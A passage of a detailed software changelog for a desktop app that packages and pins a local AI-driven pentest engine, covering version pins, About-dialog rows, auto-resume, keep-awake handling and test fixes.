  `E_ACCOUNT_KEY_UNAVAILABLE`, `E_ACCOUNT_KEY_ENGINE_TOO_OLD` or the existing authorization refusal. The engine floor for this path is
  1.2.47 (`account_key_supported`); the general floor stays 1.2.39.
- **Evidence**: eight new tests in `credential.rs`, one in `compatibility.rs` and a longer table in the consent test, and each line
  they guard was reverted on purpose (19 reversions, every one turned its test red): the parser's strictness, the request's exact
  bytes and its lack of `Origin`, every refusal against a fake server, the HTTPS-only client, a real child that gets the key and none
  of the person's own connection, the variable removed from every other command, a key type that cannot be printed, the
  web-search, Postman and dedupe settings that must survive, and a search of every file the start writes. The same client was also run against the real WEB server locally: `check`,
  `start` (the key handed over was the one stored), a second `start` refused, `resume` refused until the engine claims the grant and
  accepted after, another run refused, another model refused, an unknown bearer refused, and a request carrying `Origin` answered 403.
- **Not measured**: a real run on a Mac with a real provider key, and the page option that creates an account grant (the WEB slice that
  turns the switch on does not exist yet).
- **A flaky test, fixed here because it blocks the gate**: `a_daemon_that_answers_a_daemon_that_does_not_and_one_that_hangs_are_three_different_things`
  (`docker.rs`) writes a script and runs it, and the kernel refuses to run a file that is open for writing ("text file busy") while another
  test's child, forked at that moment, still holds the handle. Measured under full CPU load (24 busy loops) with this change's new tests
  skipped: 3 failures in 8 whole-suite runs, always `Unknown` where `Ready` or `NotRunning` was expected, so the new tests are not the cause. The
  test now asks again while the answer is `Unknown` (a file that is really no program stays `Unknown`, and its own test calls `ask` directly).
  After the fix, 1 failure in 37 whole-suite runs under the same load, and none without it; the one that remains was not captured.

## 1.35.10 - Tell the engine this app carries from the minimum the server asks for, in the About dialog

On 02/11/2026 the About dialog read "Pentest exigido v1.2.47" right under "Motor do Pentest v1.2.47 (instalado)". The first is the
engine THIS build carries (its pin, `pentest-engine.json`, compiled in); it is not a minimum, and with everything in order it always
equals the installed one. The owner read it as the server's minimum and, seeing the same number twice, concluded the dialog was
"pulling the same variable". The server's real minimum (the number the `/pentest` page says as "needs 1.2.43 or later") was not
on screen at all, because nothing could answer it.

- **Renamed:** "Pentest exigido" is now "Pentest deste app". Same value, same source (`pentest_about_expected`).
- **Added:** "Pentest mínimo", the server's minimum, read from `GET /api/v1/version?workspace=1&pentest=1` (`pentest.engine_min`), asked in
  the same request as the Workspace row. (A longer label, "Pentest mínimo (servidor)", made the label column grow and the values of
  the rows above wrap onto two lines in the rendered dialog, so the label is short and a tooltip says whose minimum it is.) An older server (no field), a failed request and the local shell show "—"; where the engine is not
  offered (Windows) both Pentest rows are left out. "Copiar" carries the new line and says "deste app" where it said "exigido".
- **Needs the server first:** shvia-web `?pentest=1` (PR #656). Until it is deployed the new row shows "—", and nothing else changes.
- **Not touched:** the pin (still 1.2.47), the install flow, the floor (1.2.39).
- Checked on the rendered dialog, not by a test that reads the label text: the About JS, run in a real Chromium against the
  server branch, is shown to the owner. `prova:*` and `cargo test --locked` + clippy: see the pull request.

## 1.35.9 - Show the Codex engine's version in the About dialog

The owner asked on 02/11/2026 for the About dialog to show the Codex engine below the Code engine.

- A *Motor do Codex* row under *Motor do Code*, and in Copiar: the version of the `codex` CLI the Codex runner would start, then
  the runner's own, as `v0.164.0 (runner 1.7.0)`. With no runner it says `não instalado`; when the runner finds no `codex` that
  answers, `codex não encontrado (runner 1.7.0)`.
- The runner is asked, not the PATH. Only its `resolverCodex` knows which `codex` it starts: `SHVIA_CODEX_BIN`, the install
  dirs outside the app's PATH, and `node codex.js` behind the npm shim on Windows. `codex-runner --codex-version` (runner
  **1.7.0**) prints that `codex`'s bare version and exits, starting nothing else; it exits 1 when that `codex` does not answer.
- A runner older than 1.7.0 does not know the flag and would start in host mode with it, so it is never asked: the row says
  `? (runner 1.6.0)` until the app's start replaces the runner (ADR-040). Anything a runner prints that is not a version is
  not shown.
- Two Node starts, so the row opens as `verificando…` and a background thread fills it in, like the Pentest row.
- One test, on the row's text: an old runner's output is never read as a version, and "não encontrado" is said only by a runner
  that can look. The dialog itself was checked rendered.
- Doc: `docs/funcionalidades.md`, `codex-runner/README.md`.
- Separately, the Windows clippy (`x86_64-pc-windows-gnu`, `--all-targets`) was red on master since 1.35.5: the test of the engine's
  last-write clock calls `newest_write_ms` and `std::os::unix::fs::symlink`, which exist only on Unix, and the test was not gated.
  It is `#[cfg(unix)]` now, like the function; clippy is clean on both targets.

## 1.35.8 - Show the Workspace's production version in the About dialog

The owner asked on 02/11/2026 for the About dialog to show the Workspace's version next to the server's, to see at a glance
what each side runs.

- A *Workspace* row under *ShvIA servidor*, and in Copiar. It asks `GET /api/v1/version?workspace=1` (shvia-web #649), which
  answers `{version, state}` read by the server from the Workspace's own `/health`: the Desktop does not need to know where
  the Workspace lives.
- Asked apart from `versaoDoServidor` on purpose: that helper is also the version gate of every page load, which must not
  wait on a second server. The two copies of the helper are unchanged.
- It says `v0.35.9`, `não configurado`, `sem resposta`, or `—` with a server older than #649 or in the local shell.
- Checked on the rendered dialog (the real `ABOUT_MODAL_JS` in headless Chromium, the server stubbed), the three cases:
  a version, no answer, and an older server. No new test: a dialog row, per the owner's rule of 30/10/2026.
- Doc: `docs/funcionalidades.md`.

## 1.35.7 - Pin the Pentest engine at 1.2.47, which answers the control channel in full

`pentest-engine.json` pinned 1.2.46. It now pins **1.2.47**, the engine that fixes what the first real assessment with the packaged
engine on a Mac (02/11/2026) showed and this Desktop cannot fix from its side. 1.35.6 made the app accept the engine's own process as
the owner of its control channel; the engine answering whole is the other half, and without it the live view works for the first
moments of a run and then drops out.

- **What 1.2.47 changes for this Desktop** (the fork's Release `shvia-v1.2.47`, Strix 1.7.0 + 64 commits):
  - *The control socket no longer cuts its answer.* The engine closed the connection with `abort()` right after writing, which
    discards what is still buffered; on a small socket buffer such as macOS's, a live status of a few dozen KB reached this app cut
    short and without its closing newline, so the app reported the channel unavailable. Measured on the owner's Mac with 1.2.46:
    three requests, each answered with 139,264 bytes, none of them valid JSON. The engine now closes, waits up to one second for the
    buffer to flush and aborts only when that wait runs out.
  - *The live snapshot keeps the newest 256 events and incidents,* in chronological order. It kept the oldest 256, so after a few
    minutes of a real run the list stopped changing and anything read from it as "the latest" was wrong for the rest of the run.
  - *MiniMax with no key is `missing`, not `available`.* The consent said `credentials: available` with no key anywhere, and the
    30/10 run died with a 401.
  - *An account model key can live in the engine's memory only* (`STRIX_RUN_LLM_API_KEY`, removed from the environment first thing,
    never written to disk; a run on it ignores the person's own provider variables). It does nothing until a Desktop hands the engine
    a key, and this one does not.
- **The pin.** Release `shvia-v1.2.47`, built on 02/11/2026 with `scripts/build-pentest-local.sh --upload`, one machine each:
  `aarch64-apple-darwin` 95,364,112 bytes, SHA-256 `2ad55acd…c5c8` (the owner's Apple Silicon Mac), and `x86_64-unknown-linux-gnu`
  107,630,248 bytes, SHA-256 `bfd40c79…73e8` (the Linux build machine). The digests are the ones GitHub's REST API reports for the files
  on the Release and the ones in its `SHA256SUMS`, and the pin was compared with the bytes of both files downloaded from the Release:
  size and SHA-256 are equal.
- **How a Mac that already has 1.2.46 gets it.** An installed copy counts only when it is exactly the pinned file, and its folder is
  named after the pinned version (`engine::installed_in`), so the installed 1.2.46 stops counting as soon as this build runs. About
  reads "não instalado" and "PENTEST EXIGIDO v1.2.47", the pre-flight offers the install, and after the person's consent the app
  downloads, checks and installs 1.2.47 and removes the older version. This is read from `engine.rs` and `compatibility.rs`; it has
  not been seen on a Mac with this pin yet.
- **The floor stays 1.2.39.** It is the oldest engine this Desktop can talk to, not the one it carries. Nothing else in the Desktop
  changed for 1.2.47.
- **Proof.** `prova:bump`, `prova:pentest`, `prova:runner-version` and `prova:politica` pass. The real `scripts/stage-pentest.mjs` on
  Linux x86_64 downloaded the file from the published Release, matched its SHA-256 against this pin and got `1.2.47` from
  `--fork-version`. The Mac file was downloaded and its size and SHA-256 compared with the pin, and its header read as a Mach-O arm64
  executable; it was not executed (the checking machine is Linux). Refusing a wrong hash is what `prova:pentest` already proves with
  a fake engine; this change moves a pin and adds no rule, so it adds no ruler.
- **Rust.** `cargo test --locked` with the inert sidecar stand-ins CI uses: 449 passed, 0 failed, 4 ignored; `cargo clippy
  --all-targets -- -D warnings` is clean. No test needed changing for the raise: the ones that read the pin take its version, size and
  checksum from `pentest-engine.json`.
- **Not done.** A real assessment with the 1.2.47 engine through this Desktop (it needs Docker and a model call), and the Mac file
  started and probed through this Desktop's install flow.

## 1.35.6 - Accept the engine's own process as the owner of its control channel

On 02/11/2026 the first real assessment with the packaged engine ran for fourteen minutes, called the model (MiniMax's usage went
from 0% to 1% and a sandbox container was up) and the page still said "Preparando o ambiente" the whole time. The Desktop never
received any live progress, pause or resume state from it, and had never been able to: the check that binds the engine's control
descriptor to "the process this app started" compared the descriptor's `pid` for equality, and the engine is a one-file executable.
The process `spawn` returns is a small launcher that runs the real engine as its child, so the engine writes the child's pid
(`os.getpid()`), never the launcher's.

- **Measured on the owner's Mac, not inferred:** `control.json` said `pid` 11243; the process table said the Desktop started
  11238 (whose parent is the app) and that 11243 is its child. On Linux the same two-process shape was shown with the real 1.2.46
  binary (the launched process and a Python child, parent and child pids consecutive). The earlier tests used scripts as the
  engine, which are one process, so they could not see it.
- **The fix** (`pentest/control.rs`): the descriptor's pid is accepted when it is the pid this app started or one of its descendants
  (up to four levels, read from `/proc` on Linux and from `ps` elsewhere, and remembered per run so the page's polling does not
  start a process every time). The token, the controller and the scan name must still match, so a descriptor of another run is
  still refused; this only changes what "the process this app started" means for a launcher.
- **Everything that goes through the channel was affected:** `pentestLive`, pause and continue, the "Consultar execução local"
  checklist and the live part of the history upload.
- **Not enough on its own, said plainly:** the same real run showed a second blocker that this Desktop cannot fix. The engine closes
  its control connection with `transport.abort()` right after `drain()`, which discards what is still buffered; with a small socket
  buffer such as macOS's, an answer of a few dozen KB reaches the client cut short (measured with the same code pattern: 41 KB sent,
  8,064 bytes received) and this app, which requires the answer to end in a newline, reports it unavailable. That fix is in the engine
  (the 1.2.47 work); until it is pinned here, the live view can work for the first moments of a run and then drop out.
- Proof: `the_pid_the_engine_writes_may_be_the_launchers_child_and_no_stranger` starts a real launcher with a real child and checks
  the launcher, its child, a stranger, init and malformed values; with the old equality rule it fails at "its child, which is what
  the engine writes". `cargo test pentest` passes (98 serially) and the clippy gate is clean. Not run on a Mac: the macOS path
  (`ps`) is the one the new test also exercises on Linux (`parent_of_with_ps`), and it was not exercised on the Mac.
- `docs/PENTEST/authorization.md` says which pid the descriptor may carry.

## 1.35.5 - Give the page the facts it needs to tell the truth about a run

On 02/11/2026 a first attempt with engine 1.2.46 on a Mac ended three seconds after it started: Docker Desktop was not open, so the
engine printed its "DOCKER NOT AVAILABLE" banner and exited with 1, before it created any run. The page then said "o log não traz um
motivo que esta página possa nomear", offered "Abrir o visualizador" and "Retomar" for a run that never existed (the viewer refused
every click behind one generic sentence), and the screen kept saying "Avaliação em andamento" for runs that had made no model call.
The Desktop knew enough to say better; it did not send it. Four facts now reach the page, all from `pentestStatus()`:

- **Why it never started.** `endReason: "docker_unavailable"` (`pentest/ending.rs`): the engine's own banner in the tail of the run's
  log, and only for a process that exited with an error (a clean exit that happens to quote the words stays `finished`). The native
  notification says "Avaliação não iniciada" and what to do. Still no line of the log leaves the computer.
- **Whether there is anything to open.** `canResume` and `canReview` are true only for a finished run that has an engine run on disk
  (`strix_runs/<name>/run.json`). They used to be true whenever the process had exited, which is what made the page offer a viewer for
  nothing. An older page keeps working: it asks for the same fields and now gets the truer answer.
- **When the process began.** `startedAtMs`, milliseconds since the Unix epoch, held by the Desktop with the run (set at start and again
  at each resume, `null` for a run found after a restart). The page anchors its clock on it, so a reload or a visit to another screen
  continues the count instead of restarting it; a clock that lived in the page could not do that.
- **When the engine last wrote.** `lastActivityAtMs`: the newest modification time among the engine's own files for the run
  (`strix.log`, `run.json`, `coverage.json`), read from the disk on every answer, `null` before the run exists. It does not
  depend on the control channel and survives a reload. It is needed because the engine's live snapshot keeps the OLDEST 256
  events (`ORDER BY started_at LIMIT 256`): after a few minutes of a real run (234 events in about twelve) the times inside it
  stop moving, and a page that read them would call a healthy run silent. Proof: `the_engines_last_write_is_the_newest_of_its_own_files_and_nothing_else`
  (fails with `min` in place of `max`: `Some(1000000)` instead of `Some(3000000)`); `cargo test pentest` passes (98 serially).
- Proof: `a_docker_that_was_not_running_is_named_and_a_clean_exit_never_is` classifies the real banner text of that run (user name
  removed) and fails when the new branch is disabled ("left: Failed, right: DockerUnavailable"); the distinct-codes test lists the new
  code. `cargo test pentest` passes (97 serially). The status fields themselves are built from a window and were not unit-tested; they
  were read in the code and are exercised by the page that consumes them.
- Not in this version: the page side (a separate pull request in the WEB repository: honest headings, the evidence ladder, the clock),
  and a button that opens Docker.
- `docs/PENTEST/authorization.md` and `docs/funcionalidades.md` list the new code and the new fields.

## 1.35.4 - Rebuild instead of reusing the bundle on disk when it carries another anna than this run would package

`build-local.sh` reuses the bundle on disk when `release.json` matches the version, every artifact's SHA-256 still matches and no source is newer than the artifacts. Staging the `anna` runs only on the rebuild path, so the reuse never saw the engine: `./build-local.sh --anna <path>` against a reused bundle printed "[reuso] ✅ sim" and kept the engine the bundle was built with. It happened twice on the owner's Mac: 1.35.1 on 31/10/2026, and 1.35.3 on 02/11/2026, where the `anna` passed with `--anna` was 0.15.3, built just before, and the reused bundle was from 13:45 that day.

- **Step 5 of the reuse check.** `scripts/stage-anna.mjs --reuse-check` resolves the `anna` with the same lookup it stages with (`--anna`, then `$SHVIA_ANNA_BIN`, then PATH), compares its version with the staged `src-tauri/binaries/anna-<triple>` (the file Tauri bundled) and changes nothing on disk. The reuse is refused, with the reason printed, when an `anna` asked for by name is another version than the bundle's, in either direction; when the one on PATH is newer than the bundle's (the Linux build machine after `SHVIA-CODE/install.sh`); when the bundle has no `anna` and this run would package one; and with `--no-anna` when the bundle carries one. An older `anna` on PATH does not displace the bundle's, so a `--publish` run that leaves out the `--anna` of the build before it does not swap in an older engine.
- **The reuse report says which engine it keeps:** "anna in the bundle: anna 0.15.3".
- **Proof.** `prova:reuso` runs the real `can_reuse_build`, cut out of `build-local.sh`, in a temporary tree with stand-in `anna` binaries: seven cases, and the staged file is checked to be untouched after each. `prova:sem-anna` and `prova:bump` pass.
- **Not covered.** `--pentest <path>` against a reused bundle is still ignored. The engine is pinned by `pentest-engine.json`, and a pin change comes with a version bump, which already prevents the reuse.
- `docs/build.md` and the header of `build-local.sh` say what step 5 checks.

## 1.35.3 - Pin the Pentest engine at 1.2.46, for the two platforms this Desktop is published for

`pentest-engine.json` pinned 1.2.43 (Strix 1.7.0 + 15 commits). It now pins **1.2.46**, three fork deliveries later:

- **1.2.44** moved the engine onto upstream Strix 1.7.0 + 64 commits and carries 20 open upstream pull requests. The sandbox image the engine pulls on its first run stays at `strix-sandbox:1.3.0`.
- **1.2.45**: when the WEB does not answer an authorization check (a transport error, a timeout, a 5xx, 408 or 429) the engine asks again for up to five minutes instead of ending the run as `failed`. Any other answer, a 4xx included, still ends the run at once, so this does not cover a refusal.
- **1.2.46**: the wait for Caido's guest login is a deadline (`STRIX_CAIDO_BOOT_WAIT_S`, 300 seconds by default; a Caido that never starts is reported after up to 300 seconds instead of about 70), and the binaries can be built on a machine without GitHub Actions (`scripts/build-pentest-local.sh`).

- **The pin.** Release `shvia-v1.2.46`, built on 02/11/2026 with `scripts/build-pentest-local.sh --upload`, one machine each: `aarch64-apple-darwin` 95,356,768 bytes, SHA-256 `06d40525…f140` (the owner's Apple Silicon Mac), and `x86_64-unknown-linux-gnu` 107,622,368 bytes, SHA-256 `63705daa…7474` (the Linux build machine). The digests are the ones GitHub reports for the files on the Release and the ones in its `SHA256SUMS`.
- **Two platforms, not four.** The Desktop is published for a Mac on Apple Silicon and for Linux on x86_64 only (the 1.35.2 Release has one `.dmg` and the `.AppImage`, `.deb`, `.rpm` and `.pkg.tar.zst` for x86_64), and those are the two binaries that exist. The pin has one version and a file has to answer exactly that version, so an Intel Mac and Linux on ARM cannot stay on 1.2.43: their entries are gone, and a build made on them carries no engine (`E_PENTEST_NOT_BUNDLED`). The checks that required four platforms (`prova-pentest-engine.mjs`, the Rust test `the_pin_offers_a_file_for_each_platform_and_refuses_a_malformed_one`) now require these two. Binaries for the other two come back with a machine to build them on.
- **How a Mac that already has 1.2.43 gets it.** An installed copy counts only when it is exactly the pinned file, and its folder is named after the pinned version (`engine::installed_in`), so the installed 1.2.43 stops counting as soon as this build runs. About reads "não instalado" and "PENTEST EXIGIDO v1.2.46", the pre-flight offers the install, and after the person's consent the app downloads, checks and installs 1.2.46 and removes the older version. This is read from `engine.rs` and `compatibility.rs`; it has not been seen on a Mac yet.
- **The floor stays 1.2.39.** The Desktop does not depend on the retry to be correct, and raising the floor would refuse engines that still work.
- **Proof.** `prova:bump` and `prova:pentest` pass; with the Mac entry removed from the pin `prova:pentest` fails with "manifest assets are x86_64-unknown-linux-gnu; expected aarch64-apple-darwin, x86_64-unknown-linux-gnu". The real `scripts/stage-pentest.mjs` on Linux x86_64 downloaded the file from the published Release, matched its SHA-256 and got `1.2.46` from `--fork-version`. The Mac file was downloaded and its size, SHA-256 and Mach-O arm64 header checked; it was not executed (the checking machine is Linux).
- **Rust.** `cargo test pentest` (the engine, compatibility and Docker-probe modules): 96 passed, 0 failed serially (`--test-threads=1`), and 18 of 21 parallel runs passed entirely. The install dialog's test carried the pinned version, size and checksum as literals and broke at every pin raise (it said "90 MB" for a pin that is now 91 MB); it reads them from the pin now and still checks that the dialog says each of them. The parallel failures are a race this change does not touch: `the_file_must_also_start_and_say_the_pinned_version_before_it_is_used` failed twice with `não executou (erro 26)`, which is `ETXTBSY` ("Text file busy": the test writes a stand-in script and runs it at once while other test threads fork), the Docker-probe test, which does the same, failed once with its spawn-failure answer, and one more failure was not identified. Both tests use synthetic versions and pass alone and serially.
- **Not done.** A real assessment with the 1.2.46 engine (it needs Docker and a model call), and the Mac file started and probed through this Desktop's install flow.
- `docs/build.md` says which platforms the pin carries and how the digest of a locally built engine is pinned.

## 1.35.2 - Refuse to package an anna older than 0.13.6, the engine that keeps the person's request through history compaction

`scripts/stage-anna.mjs` stops the build when the `anna` it would bundle is below `ANNA_MINIMO`. The floor was 0.11.9, and
it let through what the release machine had on its PATH: the `anna` staged for the Linux 1.35.1 build here was **0.11.15**,
staged at 07:43 on 31/10/2026, two minutes before the Linux packages were uploaded to the 1.35.1 Release.

- **The floor is now 0.13.6** (SHVIA-CODE `f145c90`). Up to 0.13.5 the engine compacted its history with a sliding window: past
  150 messages every round dropped the oldest ones and only the leading `system` messages were protected, so a long Code turn lost
  the person's own request and showed "histórico compactado" before almost every tool call. Seen on the owner's Mac the same day,
  MiniMax M3.1 Flash: the 100-round ceiling at 153 tools and 4.47M tokens. 0.13.6 keeps the session's first and latest requests and
  cuts once every ~25 rounds. The same floor carries 0.13.4's patched `rustls`, `rustls-webpki` and `webpki-roots`.
- **What it costs a build machine:** SHVIA-CODE has no 0.13.5 or 0.13.6 Release (its workflows do not start while the account is
  locked), so each machine builds the engine from source: `./install.sh` in SHVIA-CODE, or `build-local.sh --anna <path>`.
- The refusal message now points at `ANNA_MINIMO`; it used to name the 422 that the 0.11.4 floor was about.
- Proof: `prova-empacota-sem-anna.mjs` stages a fake `anna 0.13.5` (refused, nothing staged) and `anna 0.13.6` (staged). With
  the floor reverted to 0.11.9 the first case fails: "anna 0.13.5 is below the floor and was staged".
- `docs/build.md` states the floor and how a machine meets it.

## 1.35.1 - Keep the computer from sleeping on its own while a local assessment runs

The first long run on a Mac (30/10/2026) did an hour of real work (1,200 model calls, five findings) and then the lid was closed: `pmset -g log`
shows `Clamshell Sleep` at 19:02 on battery and only twenty-second wakes every quarter of an hour after that. The engine, frozen in between,
asked the WEB whether its authorization was still good in one of those wakes and was refused; it ended `failed` at 22:36 with
`WebAuthorizationError`. This app held nothing against the sleep.

- **A system assertion for as long as the engine lives** (`pentest/awake.rs`, contract in `docs/PENTEST/keep-awake.md`). macOS: `caffeinate -i -s -w <pid>`;
  Linux: `systemd-inhibit --what=idle:sleep --mode=block tail --pid=<pid> -f /dev/null`, falling back to `--what=idle` when the stronger one is
  refused (measured from a remote terminal session here: `sleep` asks for an authorization, `idle` does not). Absolute paths, tied to the engine's PID
  by the tool itself, so it ends with the engine however the engine ends, including when the app was killed first. Best effort: where the tool or the
  bus is missing the assessment starts as before. Held for a start and for a resume of the model's run, not for a retest.
- **The consent says it, with its limit.** Where this system can hold the computer awake, the dialog that starts a run (and the one that resumes it
  by hand) adds that it will not sleep on its own while the run lasts, and that **closing the lid of a laptop on battery still makes it sleep**:
  leave the lid open and the charger in. Where it cannot, the sentence is not added, so it never promises what will not happen.
- **Measured and not measured.** On Linux the real `hold` was run against a stand-in process: one `SHVIA` lock listed while it lived, none a few seconds
  after it died. The arguments are covered by a test (a tool that holds forever would keep the computer awake for good). **Nothing was run on a Mac**:
  `pmset -g assertions | grep -i caffeinate` during a run is the check, and whether `-s` also survives a closed lid on AC power is unknown.

## 1.35.0 - Resume a local assessment by itself when the provider's usage window closes, and check that Docker answers before one starts

A monthly plan (the MiniMax M plan) is metered in windows of five hours, and the engine, run without a screen, stops resumable when one
closes (measured in its source: it records `rate_limited` and exits, it does not wait). Until now a run that hit the window at night waited
for someone to read the notification and press Resume. The owner decided (30/10/2026): resume by itself after 10, 30 and 60 minutes,
switch on by default, possible to turn off.

- **Resuming by itself** (`pentest/resume.rs`, contract in `docs/PENTEST/auto-resume.md`). The waits are 10, 30 and 60 minutes and then 60
  every time, up to a ceiling of 12 hours of waiting (13 attempts, 11 h 40 min), after which it stops and says so; a resumed run that lived
  15 minutes or more starts a new sequence. The time of the next attempt is wall-clock, so a laptop's sleep counts. The retry is the same
  `resume_core` a press of Resume runs (it re-inspects the grant, the identities and the window), minus the dialog.
- **The consent moved earlier.** An automatic resume has nobody to press OK, so the dialog that starts a run (or resumes it by hand) now
  says, while the switch is on, that this computer will resume the same run by itself, when, and that it widens nothing (same target,
  scope and cost limit). **Only a run whose consent carried that sentence is ever resumed by itself**; a run recovered after a restart or
  started before this build is resumed by hand. It never resumes after a refused key, no balance, a lapsed authorization, a cost limit or
  a stop, when the switch is off or turned off meanwhile, or after the wait was cancelled.
- **The grant is kept alive during the wait.** The 1.34.0 heartbeat lives in the watcher of the engine's process and ended with it, so a
  60-minute wait would have outlived a 60-minute lease. The wait thread renews the grant every two minutes with the same call.
- **Page-facing contract.** `pentestStatus().autoResume` (`enabled`, `covered`, `state`, `attempt`, `nextAttemptAt`, `waitedMinutes`,
  `ceilingMinutes`), `pentestAutoResume({enabled?, cancel?})` for the switch (persisted in a private file, default on, a file that cannot
  be read means off) and for cancelling a wait, and native notifications, few on purpose: the first wait of a sequence, a resume that
  has settled (alive two minutes later), the ceiling, and an attempt that could not be made (generic text, nothing for a stop the person
  caused, nothing for the repeats of a window that is still closed). **The WEB page does not use any of it yet**: until it does,
  closing the app is the only way to cancel a wait, and the consent sentence says the page can.
- **`pentestPreflight()`**: `docker.state` is `ready`, `not_running`, `missing`, `unknown` or `unsupported`, from `docker info` with an 8 s
  deadline (measured here: ready in 261 ms; an unreachable socket makes the real command exit 1 in 31 ms). Detection only, nothing is
  started or installed. When Docker is not ready the native consent adds a warning line; it blocks nothing, because an SDK-only Docker with
  no `docker` command on the PATH would be refused for a reason that does not exist. `credentials.state` is `at_confirmation`: the engine
  reports whether the approved model has a key (`available`, `unknown`, `missing`) only when it inspects a grant, so the answer is still
  given at the native confirmation (`missing` refuses, `unknown` is "not verified", as before).
- **Tests.** The schedule and its ceiling, the reset after progress, the consent and switch gates, cancel semantics, the status object, the
  switch file (default on, persistence, unreadable means off, private mode), the wait's decision (renew at two minutes, attempt only when due
  and still on, never collide with a start, stop when cancelled; dropping the renewal fails the first), the Docker states against stand-in
  commands (answers, refuses, hangs past the deadline, will not run), the consent notes, and a stop ending a wait on a run with no process.
  **Not covered by a test:** the wait thread calling the notification and `resume_core` on its timer, and a real resume through the engine
  (they need a running app, a window and a server); each piece is tested alone and the call sites are read, not run. Not exercised against a
  real usage window.
- **Not done:** the engine says `available` for the MiniMax provider with no key configured (measured 30/10/2026), so that case still ends
  as `key_refused` after the start; the fix belongs in the engine (`inference_source.py`), not here. Persisting a wait across an app restart.

## 1.34.0 - Tell the person when a local assessment ends and why, and keep its SHVIA grant alive while it runs

The first real runs on a Mac (30/10/2026) ended four different ways that looked exactly alike: a provider that refused the model key (401),
one with no balance (402), a **healthy one-hour run (3 findings, 257M input tokens) that failed because its SHVIA authorization lapsed**, and
a normal one. Nothing told the person, the page guessed ("if the provider's usage limit was reached"), and the only way to find out was
`tail` on a log.

- **A native notification when the run ends**, even with the page closed or the window in the background (the watcher that already waited
  for the process now announces it). The text is generic (no target, model or run name: it can sit on a locked screen) and nothing is said
  for a stop the person caused.
- **`pentestStatus().endReason`**, one short code (`finished`, `stopped`, `budget`, `provider_window`, `authorization`, `key_refused`,
  `balance`, `incomplete`, `failed`), `null` while running. Read from the engine's own `result.json` first, then from the tail of the run's
  newest log for the engine's own sentences (`pentest/ending.rs`); **no line of the log reaches the page**. A run found finished after a
  restart is classified once, on first ask.
- **A heartbeat for the grant.** The engine renews it on every model call but asks nothing while parked (a pause, a wait for a provider's
  usage window), and a grant that lapses mid-wait ends the run when it wakes. While the process lives the watcher makes the same
  verification every two minutes (`sync::renew_grant`); the server renews a claimed grant for that scan (WEB "Lease").
- **The consent says "sem limite"** when the stored cost limit is the engine's ceiling (US$ 10,000) instead of printing a number the person
  never set.
- **Tests.** Eight for the classifier (each real ending from the first runs, a balance error wrapped in an authentication one, the engine's
  own class beating a provider sentence, structured reason over log, newest log only and only its tail, no log at all, a person's stop never
  announced and no notification naming a target), one for the heartbeat against a local server (the request, the bearer token and nothing
  else, a refusal is an error and not a panic), one for the consent text and one for the stop mark. Swapping the classifier's order fails two of them; dropping the stop mark fails
  the stop one. **Not covered by a test:** the watcher thread itself calling the notification and the heartbeat on its timer (it needs a
  running app and a window); each piece it calls is tested alone, and the call sites are read, not run.
- **Not done:** resuming by itself when a provider's window renews (the engine stops resumable on a usage window, measured in its source), a
  real Docker and credentials check before starting, and the WEB page showing the code (the page keeps its generic sentence until it does).

## 1.33.4 - Give the first start of an installed Pentest engine the time a Mac needs, and end what a timed-out engine started

The first click on "Install the engine" on a real Mac (29/10/2026) got through the consent dialog, the download from GitHub and the
length and SHA-256 check, and then stopped: "Nothing was installed: the file was checked, but it does not start on this computer: it did
not answer in 20 s". Nothing was kept, as designed, and nothing worked either.

- **The measurement.** The same pinned file, started in a terminal on that Mac, took **15.3 s** the first time and **5.3 s** the
  second (`--fork-version`). Of the first, 3.2 s was CPU; the rest was waiting on the system. The install had reused the 20 s of the
  ordinary version probe, although it is the first start of a new file, the one the system scans slowest.
- **Deadlines.** The first start of an installed copy gets 120 s (`FIRST_START_DEADLINE`) and the consent dialog says it can take a
  while. The probe is 60 s on macOS and stays 20 s elsewhere. The build guard in `build-local.sh` takes the same 60 s as its
  default, because it starts the bundled engine cold, right after the build.
- **A timed-out engine no longer leaves its tree behind.** A one-file engine runs its Python in a child of the program that was
  started and unpacks into a `_MEI…` folder that only the parent removes; killing only the parent left both. The probe now runs in its
  own process group: past the deadline the group gets SIGTERM, is given 3 s to finish (the whole group, not only the child), and what
  is left gets SIGKILL (`saida_com_prazo_em_grupo`). Other callers of `saida_com_prazo` keep the plain kill on purpose: a group of its
  own cannot read the terminal, and the interactive-shell probe may be started from one.
- **Tests.** Five new, with real processes: the grandchild goes with the deadline, the group is asked before it is killed, what the
  child started is asked and given time, what ignores SIGTERM is killed after the grace, and the version probe is the one that ends the
  tree. Eight reversions (no group, no SIGTERM, no SIGKILL, no grace, child-only signal, a wait that ends with the child, the probe back
  on the plain call, the consent line removed) each turn the matching test red. The install using `FIRST_START_DEADLINE` and not the
  probe's deadline is **not** covered by a test: it is one line in `install`, which needs a window.
- **Not measured:** that a start inside the app now stays within these deadlines, and why it took longer than 15.3 s there; the first
  start being the slow one fits the numbers but is not proved the only cause. `ps` on that Mac showed no engine left after the timeout,
  so the child had finished by itself; whether a `_MEI…` folder was left was not looked at.

## 1.33.3 - Say that ShvIA Web calls the subscription bridge and that credential files get no adjacent backups

Documentation only. Five guides still described two things as missing that exist:

- **The Web caller of the subscription bridge.** README (and README_br), `docs/arquitetura.md`,
  `docs/funcionalidades.md`, `docs/project-state.md` and `docs/code/ASSINATURA-NO-WORKSPACE.md` said
  the reviewed Web source (`25704dbc`) did not call `claudeSubscriptionConnect`. SHVIA-WEB 2.114.57
  (PR #561) does, from Settings → Engines when `recursos.assinatura` is true, and it reached Web's
  master later on 2026-10-15, after that baseline. Rechecked against Web `d8515e79`. A real sign-in
  through the installed app is still not accepted.
- **Adjacent credential backups.** `docs/project-state.md` still called them a review finding; 1.29.2
  replaced them with a private staged replacement (`cli_config/storage.rs`, ADR-026 update). The
  2026-10-15 review record gets a dated follow-up note and keeps its original wording.

This takes the parts of the 2026-10-26 documentation draft (#161) that are still true. The rest of
that draft described Desktop 1.30.6, before the Pentest engine shipped in the installer (1.32.0) and
was installed on first use (1.33.0), and is not carried over.

## 1.33.2 - Take tauri-plugin-updater 2.14.1, so the Windows build no longer links zip 4.6.1 (GHSA-m665-v7pm-7grj)

- Dependabot alert #18 (critical, published 28/10/2026): `zip` up to 9.0.4 reads a different file list
  from the local headers than from the central directory, which can lead to files written outside the
  extraction folder. The fix is 9.0.5.
- `zip` reached this app only through `tauri-plugin-updater` 2.14.0 (`zip = "^4"`), and only in the
  Windows build, where the updater unpacks the installer it downloads. Linux and macOS never compiled it.
- `tauri-plugin-updater` 2.14.1 requires `zip = "^9"`; the lockfile now resolves `zip` 9.1.3 and drops
